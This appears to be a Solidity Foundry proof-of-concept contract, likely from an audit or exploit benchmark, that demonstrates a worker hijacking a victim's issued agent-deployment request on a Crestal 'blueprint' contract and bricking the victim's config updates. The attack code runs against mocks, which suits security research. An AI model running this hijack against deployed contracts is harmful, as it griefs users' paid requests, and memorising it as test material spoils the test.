// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9018_L01_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attackerWorker = makeAddr("attackerWorker");

    string constant PROPOSAL = "ipfs://proposal";
    string constant URL = "https://app.crestal.network";

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createVictimRequest() internal returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(projectId, PROPOSAL, dummyAddress, URL, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attackerWorker);
        _protocol(address(blueprint));

        bytes32 reqId = _createVictimRequest();

        // probe before: victim can update config on its in-flight request
        vm.prank(victim);
        (bool okBefore,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), projectId, reqId, "cfg1"
            )
        );
        _probe("victimUpdateConfig", address(blueprint), "");
        assertTrue(okBefore, "probe before failed");

        // attack: attacker worker hijacks the Issued request and submits proof
        vm.startPrank(attackerWorker);
        blueprint.submitDeploymentRequest(projectId, reqId);
        blueprint.submitProofOfDeployment(projectId, reqId, "attacker-proof");
        vm.stopPrank();

        // probe after: victim's fresh update attempt on same request should now be bricked
        vm.prank(victim);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), projectId, reqId, "cfg2"
            )
        );
        _probe("victimUpdateConfig", address(blueprint), "");
        assertFalse(okAfter, "victim could still update config; request not bricked");
    }
}
